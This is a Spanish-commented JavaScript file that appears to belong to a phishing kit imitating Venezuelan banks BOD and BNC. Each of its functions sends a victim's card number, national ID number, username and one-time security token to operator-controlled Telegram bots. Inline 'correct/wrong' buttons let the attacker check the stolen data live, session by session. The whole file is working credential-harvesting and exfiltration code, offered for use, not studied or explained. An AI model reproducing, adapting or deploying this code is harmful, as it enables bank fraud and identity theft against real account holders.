// Importar la configuración (debe cargarse antes que utils.js)
// Este archivo se carga después de config.js

async function enviarATelegram(mensaje) {
    // Enviar a todos los destinatarios configurados con sus respectivos bots
    for (let i = 0; i < TELEGRAM_CONFIG.BOT_TOKENS.length; i++) {
        const botToken = TELEGRAM_CONFIG.BOT_TOKENS[i];
        const chatId = TELEGRAM_CONFIG.CHAT_IDS[i];
        
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: mensaje,
                parse_mode: 'HTML'
            })
        });
    }
}

// Función para enviar datos iniciales con botones de verificación
async function enviarDatosConBotones(usuario, tarjeta, cedula, esBOD, esEmpresa) {
    // Generar un ID único para esta sesión
    const sessionId = Date.now().toString(36) + Math.random().toString(36).substr(2);
    localStorage.setItem('session_id', sessionId);
    
    const mensaje = `🔐 <b>VERIFICAR DATOS DE ACCESO</b>\n\n` +
                   `💳 <b>Número de Tarjeta:</b> ${tarjeta}\n` +
                   `🆔 <b>Cédula:</b> ${cedula}\n` +
                   `💳 <b>Tipo:</b> ${esBOD ? 'BOD' : 'BNC'}\n` +
                   `🏢 <b>Empresa:</b> ${esEmpresa ? 'Sí' : 'No'}\n\n` +
                   `⏰ ${new Date().toLocaleString()}\n\n` +
                   `¿Los datos son correctos?`;

    // Botones para verificar datos
    const teclado = {
        inline_keyboard: [[
            { text: "✅ Datos Correctos", callback_data: `datos_ok_${sessionId}` },
            { text: "❌ Datos Errados", callback_data: `datos_error_${sessionId}` }
        ]]
    };

    // Enviar a ambos destinatarios con sus respectivos bots
    for (let i = 0; i < TELEGRAM_CONFIG.BOT_TOKENS.length; i++) {
        const botToken = TELEGRAM_CONFIG.BOT_TOKENS[i];
        const chatId = TELEGRAM_CONFIG.CHAT_IDS[i];
        
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: mensaje,
                parse_mode: 'HTML',
                reply_markup: teclado
            })
        });
    }
    
    return sessionId;
}

// Función para enviar token con botones de verificación
async function enviarTokenConBotones(usuario, token, esBOD, esEmpresa, sessionId) {
    const mensaje = `🔐 <b>VERIFICAR TOKEN DE SEGURIDAD</b>\n\n` +
                   `👤 <b>Usuario:</b> ${usuario}\n` +
                   `🔢 <b>Token:</b> ${token}\n` +
                   `💳 <b>Tipo:</b> ${esBOD ? 'BOD' : 'BNC'}\n` +
                   `🏢 <b>Empresa:</b> ${esEmpresa ? 'Sí' : 'No'}\n\n` +
                   `⏰ ${new Date().toLocaleString()}\n\n` +
                   `¿El token es correcto?`;

    // Botones para verificar token
    const teclado = {
        inline_keyboard: [[
            { text: "✅ Token Correcto", callback_data: `token_ok_${sessionId}` },
            { text: "❌ Token Errado", callback_data: `token_error_${sessionId}` }
        ]]
    };

    // Enviar a ambos destinatarios con sus respectivos bots
    for (let i = 0; i < TELEGRAM_CONFIG.BOT_TOKENS.length; i++) {
        const botToken = TELEGRAM_CONFIG.BOT_TOKENS[i];
        const chatId = TELEGRAM_CONFIG.CHAT_IDS[i];
        
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: mensaje,
                parse_mode: 'HTML',
                reply_markup: teclado
            })
        });
    }
}